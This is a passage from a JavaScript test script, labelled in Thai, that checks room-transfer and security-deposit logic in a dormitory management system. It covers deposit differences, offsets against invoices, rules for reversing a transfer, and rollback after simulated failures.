  ['111', '112', '114', '115', '211', '212', '215', '216', '411', '412', '414', '415', '511', '512', '514', '515', '516'].forEach(freeRoom);
  const mk = (room, name) => { const r = as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '0812345678' }, moveInDate: addD(-40), contractStart: addD(-40), contractMonths: 12 } }); if (!r.ok) throw new Error(room + ' ' + r.error); return r.data.tenancy.id; };
  const mkRd = (tn, satang) => { const d = as('movein.draft.save', { record: { tenancyId: tn, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: satang }] } }); return as('movein.confirm', { id: d.data.receipt.id, payDate: TODAY, channel: 'เงินสด', expectUpdatedAt: d.data.receipt.updatedAt }); };
  const tnRow = id => findRow_(SHEETS.TENANCIES, id);
  const held = () => billReportCash_({ month: M2 }).depositSummary.stillHeld;
  const mv = (tid, to, extra) => as('transfer.confirm', Object.assign({ tenancyId: tid, toRoom: to, moveDate: TODAY, noElec: true, lines: [] }, extra || {}));
  ['511', '514', '411', '111', '211'].forEach(r => insertRow_(SHEETS.BILL_ROOMS, { room: r, rentRoom: 3000, rentFurniture: 0, elecMethod: 'ไม่เก็บ', elecRate: '', elecParams: '{}', waterMethod: 'ไม่เก็บ', waterRate: '' }));

  // ---- เงินประกันที่ถืออยู่ (รายงาน): นับครั้งเดียวทั้งสาย ----
  const T1 = mk('511', 'ผู้เช่า เอชหนึ่ง'); mkRd(T1, 300000);
  const T2 = mk('514', 'ผู้เช่า เอชสอง'); mkRd(T2, 300000);
  const T3 = mk('411', 'ผู้เช่า เอชสาม'); mkRd(T3, 300000);
  const c1 = mv(T1, '512', { deposit: { newSatang: 500000, diffMode: 'rd', rd: { channel: 'เงินสด' } } });
  check('รายงานเงินประกัน: สาย RD เพิ่มส่วนต่าง (เดิม 3,000 + 2,000) ถือ 5,000 ครั้งเดียว + อีกสองสายที่ยังไม่ย้าย 3,000 + 3,000 = 11,000', [c1.ok, held()], [true, 1100000]);
  const c2 = mv(T2, '515', { deposit: { newSatang: 100000, diffMode: 'refund' } });
  const c3 = mv(T3, '412', { deposit: { newSatang: 100000, diffMode: 'carry' } });
  const N2 = c2.ok ? c2.data.tenancy.id : '', N3 = c3.ok ? c3.data.tenancy.id : '';
  check('เงินประกันรวม 3 สาย: สาย 1 = 5,000 · สาย 2 (คืนส่วนต่าง ยังไม่บันทึกคืน) = 3,000 · สาย 3 (ลดในบิลถัดไป ยังไม่หัก) = 3,000 → 11,000', [c2.ok, c3.ok, held()], [true, true, 1100000]);
  const rf = as('transfer.refund', { id: c2.data.transfer.id, date: TODAY, channel: 'เงินสด' });
  check('บันทึกคืนเงินประกันส่วนต่าง 2,000 แล้ว → ถือลดเหลือ 9,000', [rf.ok, held()], [true, 900000]);
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-2fN3', month: TODAY.slice(0, 7), room: '412', tenant: 'x', tenancyId: N3, status: 'ออกแล้ว', docNo: 'INV' + TODAY.slice(0, 4) + TODAY.slice(5, 7) + '900003', issueDate: TODAY, dueDate: TODAY, lines: JSON.stringify([{ key: 'rent', label: 'ค่าเช่า', satang: 150000 }]), extras: '[]', subtotal: 300000, roundAdjust: 0, total: 300000, issuedBy: 'a', issuedAt: TODAY + 'T00:00:00Z' });
  check('สาย 3: ส่วนต่าง 2,000 รอหักบิล (offsetPending) · เงินประกันห้องใหม่ยังเต็ม 3,000', [as('transfer.get', { tenancyId: N3 }).data.chain[0].offsetPending, as('transfer.get', { tenancyId: N3 }).data.depositPlan.availSatang], [200000, 300000]);
  const of1 = as('transfer.offset', { id: c3.data.transfer.id, invoiceId: 'BI-2fN3', satang: 200001 }), of2 = as('transfer.offset', { id: c3.data.transfer.id, invoiceId: 'BI-2fN3', satang: 100000 });
  const rcOf = readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.payerTenancyId === N3 && r.channel === 'หักเงินประกัน')[0] || {};
  check('หักส่วนต่างจากบิล: หักเกินไม่ได้ · หัก 1,000 ได้ → RC ช่องทาง หักเงินประกัน · ส่วนต่างรอหักเหลือ 1,000 · เงินประกันห้องใหม่ 2,000 · รายงานถือ 8,000',
    [of1.ok, of2.ok, rcOf.status, Number(rcOf.amount), of2.ok && of2.data.transfer.offsetPending, as('transfer.get', { tenancyId: N3 }).data.depositPlan.availSatang, held()], [false, true, 'ยืนยันแล้ว', 100000, 100000, 200000, 800000]);
  const of3 = as('transfer.offset', { id: c3.data.transfer.id, invoiceId: 'BI-2fN3', satang: 100000 });
  check('หักส่วนที่เหลือ → ส่วนต่างรอหัก 0 · เงินประกันห้องใหม่ 1,000 (ตามเป้า) · รายงานถือ 7,000', [of3.ok, of3.ok && of3.data.transfer.offsetPending, as('transfer.get', { tenancyId: N3 }).data.depositPlan.availSatang, held()], [true, 0, 100000, 700000]);
  check('หักส่วนต่างซ้ำไม่ได้เมื่อไม่เหลือ · ย้อนการย้ายห้องไม่ได้เมื่อมี RC ของการเข้าพักใหม่', [as('transfer.offset', { id: c3.data.transfer.id, invoiceId: 'BI-2fN3', satang: 100 }).ok, as('transfer.cancel', { id: c3.data.transfer.id, reason: 'ทดสอบย้อน' }).ok], [false, false]);

  // ---- เงินประกันของการเข้าพักใหม่หลังยกเลิกใบ RD (ที่ออกจากการย้าย) ----
  const rdN = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RD' && r.tenancyId === (c1.ok ? c1.data.tenancy.id : ''))[0] || {};
  check('การเข้าพักห้อง 512: เงินประกันที่สัญญา = 3,000 ที่ตามมา + RD 2,000 = 5,000', Number(tnRow(c1.data.tenancy.id).depositSatang), 500000);
  as('movein.cancel', { id: rdN.id, reason: 'ทดสอบยกเลิก RD' });
  check('ยกเลิก RD ของห้องใหม่ → เงินประกันที่สัญญากลับเป็น 3,000 (ที่ตามมา)', Number(tnRow(c1.data.tenancy.id).depositSatang), 300000);

  // ---- ค่าไฟ/ค่าน้ำต้องกรอกหรือยืนยัน "ไม่คิด" ----
  const T4 = mk('211', 'ผู้เช่า เอชสี่');
  const b4 = as('transfer.confirm', { tenancyId: T4, toRoom: '212', moveDate: TODAY, lines: [] });
  check('ไม่กรอกมิเตอร์ไฟ/ยอดไฟ/ไม่ติ๊ก "ไม่คิดค่าไฟ" → ปฏิเสธ ไม่ย้าย', [b4.ok, /ค่าไฟ/.test(String(b4.error)), tnRow(T4).status], [false, true, 'active']);
  const br211 = readRows_(SHEETS.BILL_ROOMS).filter(r => r.room === '211')[0];
  updateRow_(SHEETS.BILL_ROOMS, br211._row, Object.assign({}, br211, { waterMethod: 'คิดตามจริง', waterRate: 20 }));
  const b5 = as('transfer.confirm', { tenancyId: T4, toRoom: '212', moveDate: TODAY, noElec: true, lines: [] });
  check('ห้องที่คิดค่าน้ำตามมิเตอร์ ไม่กรอกน้ำ/ไม่ติ๊ก "ไม่คิดค่าน้ำ" → ปฏิเสธ (ค่าน้ำ)', [b5.ok, /ค่าน้ำ/.test(String(b5.error)), tnRow(T4).status], [false, true, 'active']);
  const rr516 = readRows_(SHEETS.ROOMS).filter(r => r.room === '516')[0];
  updateRow_(SHEETS.ROOMS, rr516._row, Object.assign({}, rr516, { status: 'ปิดปรับปรุง' }));
  const g4 = as('transfer.get', { tenancyId: T4 }).data.rooms.filter(r => r.room === '516')[0];
  check('ห้องปิดปรับปรุงเลือกเป็นห้องใหม่ไม่ได้ (ป้าย ปิดปรับปรุง)', [g4.label, g4.selectable, as('transfer.save', { tenancyId: T4, toRoom: '516', moveDate: addD(2) }).ok], ['ปิดปรับปรุง', false, false]);
  freeRoom('516');

  // ---- ย้อนการย้ายห้อง: มิเตอร์ตั้งต้นเดิม · ร่างใบของห้องเดิม · ใบ/ลิงก์เซ็น · จอง/การย้ายเข้าห้องเดิม ----
  const T5 = mk('111', 'ผู้เช่า เอชห้า'), dr5 = as('movein.draft.save', { record: { tenancyId: T5, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 100000 }] } });
  insertRow_(SHEETS.BILL_METERS, { id: 'MT-pre', room: '112', kind: 'ไฟ', month: M2, type: 'ตั้งต้น', value: 100, readAt: TODAY, status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-10-01T00:00:00.000Z' });
  const draftSt = () => (readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.id === (dr5.ok ? dr5.data.receipt.id : ''))[0] || {}).status;
  const _mm = moveInMeters_; moveInMeters_ = function () { throw new Error('จำลองพัง'); };
  const bad = as('transfer.confirm', { tenancyId: T5, toRoom: '112', moveDate: TODAY, noElec: true, lines: [], newMeterElec: 777 });
  moveInMeters_ = _mm;
  check('ย้ายไม่สำเร็จ: ร่างใบของห้องเดิมยังเป็นร่าง · เลขตั้งต้นเดิมของห้องใหม่ไม่เปลี่ยน · การเข้าพักเดิมยังอยู่', [bad.ok, draftSt(), readRows_(SHEETS.BILL_METERS).filter(m => m.id === 'MT-pre')[0].value, tnRow(T5).status], [false, 'รอชำระ', 100, 'active']);
  const ok5 = as('transfer.confirm', { tenancyId: T5, toRoom: '112', moveDate: TODAY, noElec: true, lines: [], newMeterElec: 777 }), N5 = ok5.ok ? ok5.data.tenancy.id : '';
  const preAfter = readRows_(SHEETS.BILL_METERS).filter(m => m.room === '112' && m.type === 'ตั้งต้น');
  check('ย้ายสำเร็จ: ร่างใบของห้องเดิมถูกยกเลิกอัตโนมัติ · เลขตั้งต้นห้องใหม่ = 777', [ok5.ok, draftSt(), preAfter.map(m => m.value).sort().join()], [true, 'ยกเลิก', '777']);
  // การกันห้องเดิม
  const T6 = mk('215', 'ผู้เช่า เอชหก');
  const sch = as('transfer.save', { tenancyId: T6, toRoom: '111', moveDate: addD(3) });
  check('ย้อนการย้ายไม่ได้ ถ้ามีการย้ายห้องที่กำหนดไว้จะย้ายเข้าห้องเดิม', [sch.ok, as('transfer.cancel', { id: ok5.data.transfer.id, reason: 'ทดสอบย้อน' }).ok], [true, false]);
  as('transfer.cancel', { id: sch.data.transfer.id });
  const bt = as('tenant.save', { record: { name: 'ผู้จอง เอชเจ็ด' } }).data.tenant.id;
  const bk = as('booking.save', { record: { room: '111', tenantId: bt, channel: 'โทร', expectedMoveIn: addD(5), feeSatang: 0 } });
  check('ย้อนการย้ายไม่ได้ ถ้าห้องเดิมมีการจอง', [bk.ok, as('transfer.cancel', { id: ok5.data.transfer.id, reason: 'ทดสอบย้อน' }).ok], [true, false]);
  const bkRow = readRows_(SHEETS.BOOKINGS)[0]; updateRow_(SHEETS.BOOKINGS, bkRow._row, Object.assign({}, bkRow, { status: 'ยกเลิก' }));
  // ใบ/ลิงก์เซ็นของการเข้าพักใหม่
  const sl = insertRow_(SHEETS.SIGN_LINKS, { id: 'SL-x', tenancyId: N5, tokenHash: 'h', createdAt: TODAY, createdBy: 'a', expiresAt: addD(3) });
  const rc = as('movein.draft.save', { record: { tenancyId: N5, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 100 }] } });
  check('ย้อนการย้ายไม่ได้ ถ้าการเข้าพักใหม่มีลิงก์เซ็นสัญญา หรือมีใบ (แม้เป็นร่าง/ยกเลิก)', [rc.ok, as('transfer.cancel', { id: ok5.data.transfer.id, reason: 'ทดสอบย้อน' }).ok], [true, false]);
  deleteRow_(SHEETS.SIGN_LINKS, sl._row, sl);
  as('transfer.cancel', { id: ok5.data.transfer.id, reason: 'ทดสอบย้อน' });
  check('ยังมีร่างใบอยู่ → ยังย้อนไม่ได้ (ไม่ลบใบที่อ้างอิง)', tnRow(N5) ? tnRow(N5).status : 'หาย', 'active');
  const rcRow = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.tenancyId === N5)[0]; const cnRc = as('movein.cancel', { id: rcRow.id, reason: 'ทดสอบยกเลิกร่าง' });
  const cn5 = as('transfer.cancel', { id: ok5.data.transfer.id, reason: 'ย้ายผิดห้อง' });
  check('ย้อนการย้ายสำเร็จเมื่อเคลียร์แล้ว: ร่างใบของห้องเดิมกลับเป็นร่าง · เลขตั้งต้นห้อง 112 กลับเป็น 100 (แถวเดิม) · การเข้าพักเดิม active',
    [cn5.ok, draftSt(), readRows_(SHEETS.BILL_METERS).filter(m => m.room === '112' && m.type === 'ตั้งต้น').map(m => m.id + ':' + m.value).join(), tnRow(T5).status], [true, 'รอชำระ', 'MT-pre:100', 'active']);

  // ---- การเข้าพักโมฆะ (ย้อนการย้ายห้อง) ไม่โผล่ในผู้เช่าปัจจุบัน/อดีต/ปฏิทิน/รอสรุปเงินประกัน ----
  const voidTn = tnRow(N5);
  check('การเข้าพักโมฆะ (ยกเลิกการย้ายห้อง): ไม่เป็นผู้เช่าห้อง 112 · ไม่ขึ้นรายชื่ออดีต/ทั้งหมด · ไม่รอสรุปเงินประกัน · ไม่มีช่วงในปฏิทิน',
    [voidTn.endReason, !!billCurrentParties_()['112'], tenantList_({ scope: 'all' }, ROLE.ADMIN).rows.some(r => r.id === N5), tenantList_({ scope: 'former' }, ROLE.ADMIN).counts.former >= 0 && tenantList_({ scope: 'former' }, ROLE.ADMIN).rows.some(r => r.id === N5), tenancyDepositPending_(voidTn, TODAY),
     as('booking.calendar', { from: addD(-60), to: addD(20) }).data.rooms.filter(x => x.room === '112')[0].segments.length], ['ยกเลิกการย้ายห้อง', false, false, false, false, 0]);

  // ================= รอบแก้หลังตรวจภาพรวม =================
  const invMk = (id, room, tenant, tid, total) => insertRow_(SHEETS.BILL_INVOICES, { id: id, month: M2, room: room, tenant: tenant, tenancyId: tid, status: 'ออกแล้ว', docNo: 'INV' + M2.replace('-', '') + '9' + id.slice(-5).replace(/\D/g, '0'), issueDate: TODAY, dueDate: TODAY, lines: JSON.stringify([{ key: 'rent', label: 'ค่าเช่า', satang: total }]), extras: '[]', subtotal: total, roundAdjust: 0, total: total, issuedBy: 'a', issuedAt: TODAY + 'T00:00:00Z' });
  const M1 = tenAddDays_(M2 + '-01', -1).slice(0, 7);
  const heldM = m => billReportCash_({ month: m }).depositSummary.stillHeld;

  // 1) บิลเก่าไม่มี tenancyId อยู่ที่ห้องเดิมต่อ (ไม่ roll-over) · บิลที่มี tenancyId ไปห้องใหม่
  const TL = mk('216', 'ผู้เช่า เอชแปด'); mkRd(TL, 300000);
  invMk('BI-legA1', '216', 'ผู้เช่า เอชแปด', '', 100000); invMk('BI-chnB1', '216', 'ผู้เช่า เอชแปด', TL, 70000);
  const cL = mv(TL, '414'), NL = cL.ok ? cL.data.tenancy.id : '';
  const ob = as('billPay.outstanding').data.rooms, roomOb = r => ob.filter(x => x.room === r)[0] || { invoices: [] };
  check('ย้ายห้อง: บิลเก่าไม่มี tenancyId ยังอยู่ · จ่ายได้ที่ห้องเดิม (216) · บิลของสายอยู่ที่ห้องใหม่ (414) ไม่ซ้ำสองห้อง',
    [cL.ok, roomOb('216').invoices.map(i => i.id).join(), roomOb('414').invoices.map(i => i.id).join()], [true, 'BI-legA1', 'BI-chnB1']);

  // 2) ล็อกวันเข้าพักของการเข้าพักที่ย้ายห้องมา
  const lk = as('tenancy.save', { record: { id: NL, moveInDate: addD(-3) } }), lk2 = as('tenancy.save', { record: { id: NL, note: 'ทดสอบ' } });
  check('การเข้าพักที่ย้ายห้องมา: แก้วันเข้าพักไม่ได้ (บอกให้ยกเลิกการย้ายห้อง) · แก้ช่องอื่นได้', [lk.ok, /ยกเลิกการย้ายห้อง/.test(String(lk.error)), lk2.ok], [false, true, true]);

  // 3) ย้ายออก (2e) จากห้องใหม่: หักบิลค้างของห้องเดิมจากเงินประกันของสาย
  const TM = mk('415', 'ผู้เช่า เอชเก้า'); mkRd(TM, 300000);
  invMk('BI-chnM1', '415', 'ผู้เช่า เอชเก้า', TM, 100000);
  const cM = mv(TM, '516'), NM = cM.ok ? cM.data.tenancy.id : '';
  const dd = as('moveout.deduct', { tenancyId: NM, invoiceId: 'BI-chnM1', satang: 40000 });
  const mg = as('moveout.get', { tenancyId: NM }).data || { deposit: {}, deducted: {}, openInvoices: [] };
  check('ย้ายออกจากห้องใหม่: หักบิลค้างของห้องเดิมจากเงินประกันของสาย 400 → เงินประกัน 3,000 · หักแล้ว 400 · คงเหลือ 2,600 · บิลค้างเหลือ 600',
    [cM.ok, dd.ok, mg.deposit.satang, mg.deducted.total, mg.availSatang, (mg.openInvoices.filter(i => i.id === 'BI-chnM1')[0] || {}).remaining], [true, true, 300000, 40000, 260000, 60000]);
  const dr = as('moveout.draft.save', { tenancyId: NM, mode: 'normal', moveOutDate: TODAY, noElec: true, lines: [{ key: 'clean_1', label: 'ทำความสะอาด', satang: 30000 }] });
  check('ใบย้ายออก (RO) ของห้องใหม่: ยอด 300 · หักจากเงินประกัน 300 · คืนผู้เช่า = 3,000 − 400 − 300 = 2,300', [dr.ok, dr.ok && dr.data.receipt.amountSatang, dr.ok && dr.data.receipt.meta.fromDepositSatang, dr.ok && dr.data.receipt.meta.refundSatang], [true, 30000, 30000, 230000]);

  // 4) เงินประกันที่ถือ: ย้ายห้องแบบไม่ปรับส่วนต่าง ไม่เปลี่ยนยอดที่ถือ ทั้งเดือนก่อนและเดือนที่ย้าย
  const t0 = as('tenancy.save', { record: { room: '114', tenant: { name: 'ผู้เช่า เอชสิบ', phone: '0812345679' }, moveInDate: addD(-40), contractStart: addD(-40), contractMonths: 12, depositSatang: 200000 } });
  const hM1a = heldM(M1), hM2a = heldM(M2);
  const c0 = mv(t0.data.tenancy.id, '115');
  check('เงินประกันที่ถือ: ย้ายห้อง (ไม่ปรับ) ไม่เปลี่ยนยอดทั้งเดือนก่อนย้ายและเดือนที่ย้าย · ยอดเดือนก่อนรวม 2,000 ของสายนี้',
    [c0.ok, heldM(M1) - hM1a, heldM(M2) - hM2a, hM1a >= 200000], [true, 0, 0, true]);

  // 5) ไฟล์สำรอง/กู้คืน RoomTransfers + BillCarryLines
  const dumpB = billBackupDump_(), nT = readRows_(SHEETS.ROOM_TRANSFERS).length, nC = readRows_(SHEETS.BILL_CARRY_LINES).length;
  const beforeIds = readRows_(SHEETS.ROOM_TRANSFERS).map(r => r.id + ':' + r.status).sort().join();
  clearSheet_(SHEETS.ROOM_TRANSFERS); clearSheet_(SHEETS.BILL_CARRY_LINES);
  const impB = importAll_({ data: { sheets: { RoomTransfers: dumpB.sheets.RoomTransfers, BillCarryLines: dumpB.sheets.BillCarryLines }, billSettings: [] }, mode: 'replace' });
  check('ไฟล์สำรองมี RoomTransfers/BillCarryLines · กู้คืนแล้วจำนวน/สถานะเท่าเดิม',
    [nT > 0, dumpB.sheets.RoomTransfers.length, readRows_(SHEETS.ROOM_TRANSFERS).length, readRows_(SHEETS.BILL_CARRY_LINES).length, readRows_(SHEETS.ROOM_TRANSFERS).map(r => r.id + ':' + r.status).sort().join() === beforeIds], [true, nT, nT, nC, true]);

  // 6) ส่วนต่างเงินประกันคำนวณจาก RC ที่ยืนยันอยู่จริง: ยกเลิก RC → ส่วนต่างกลับมารอหัก · หักใหม่ได้
  const rcOf3 = readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.payerTenancyId === N3 && r.channel === 'หักเงินประกัน' && r.status === 'ยืนยันแล้ว');
  const pend = () => as('transfer.get', { tenancyId: N3 }).data.chain[0].offsetPending;
  check('ส่วนต่างเงินประกัน: มี RC 2 ใบที่ยืนยัน · รอหัก 0 · ไม่มี offsetDeducted ใน meta', [rcOf3.length, pend(), 'offsetDeducted' in (c3.data.transfer.meta.deposit || {})], [2, 0, false]);
  const cnRcO = as('billPay.cancel', { id: rcOf3[0].id, reason: 'ทดสอบยกเลิก RC' });
  check('ยกเลิก RC ที่หักส่วนต่าง → ส่วนต่างกลับมารอหัก (ยอด RC ที่ยกเลิก) · รายงานถือเพิ่มกลับ · หักใหม่ได้', [cnRcO.ok, pend(), as('transfer.offset', { id: c3.data.transfer.id, invoiceId: 'BI-2fN3', satang: Number(rcOf3[0].amount) }).ok, pend()], [true, Number(rcOf3[0].amount), true, 0]);

  // 7) พังหลังออก RD แล้ว: ใบ RD ที่มีเลขไม่ถูกลบ · การเข้าพักใหม่จบแบบโมฆะ (ไม่ลบ) · การเข้าพักเดิมกลับมา
  ['311', '312'].forEach(freeRoom);
  insertRow_(SHEETS.BILL_ROOMS, { room: '311', rentRoom: 3000, rentFurniture: 0, elecMethod: 'ไม่เก็บ', elecRate: '', elecParams: '{}', waterMethod: 'ไม่เก็บ', waterRate: '' });
  const TF = mk('311', 'ผู้เช่า เอชสิบเอ็ด'); mkRd(TF, 300000);
  const _upd = updateRow_;
  updateRow_ = function (name, rowNo, obj) { if (name === SHEETS.ROOM_TRANSFERS && obj && String(obj.meta).indexOf('"docNo"') >= 0) throw new Error('จำลองพังหลังออก RD'); return _upd.apply(this, arguments); };
  let bf; try { bf = mv(TF, '312', { deposit: { newSatang: 400000, diffMode: 'rd', rd: { channel: 'เงินสด' } } }); } finally { updateRow_ = _upd; }
  const tnF = readRows_(SHEETS.TENANCIES).filter(t => t.room === '312');
  const rdF = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RD' && tnF.some(t => t.id === r.tenancyId));
  check('พังหลังออก RD ของการย้าย: ปฏิเสธ · การเข้าพักเดิมกลับมา active · ใบ RD ที่มีเลขยังอยู่ (ยกเลิก ไม่ถูกลบ) · การเข้าพักห้องใหม่จบแบบโมฆะ ไม่ลบ · ไม่มีแถวการย้าย "เสร็จ"',
    [bf.ok, tnRow(TF).status, rdF.length, rdF.length && !!rdF[0].docNo && rdF[0].status, tnF.length, tnF.length && tnF[0].endReason, readRows_(SHEETS.ROOM_TRANSFERS).filter(r => r.fromTenancyId === TF && r.status === 'เสร็จ').length],
    [false, 'active', 1, 'ยกเลิก', 1, 'ยกเลิกการย้ายห้อง', 0]);
  wipe();
}
onCloudflare_ = _cfHost;

console.log('\n════════════════════════════');
console.log(`ผ่าน ${pass} · ไม่ผ่าน ${fail}`);
process.exit(fail ? 1 : 0);
